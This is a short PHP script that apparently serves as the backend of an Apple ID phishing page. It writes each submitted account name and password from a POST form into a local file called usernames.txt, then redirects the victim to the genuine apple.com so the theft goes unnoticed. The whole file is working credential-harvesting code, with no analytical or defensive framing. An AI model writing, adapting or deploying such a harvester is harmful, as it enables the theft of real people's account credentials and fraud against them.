<?php

file_put_contents("usernames.txt", "Account: " . $_POST['apple'] . " Pass: " . $_POST['pw'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://www.apple.com');
exit();
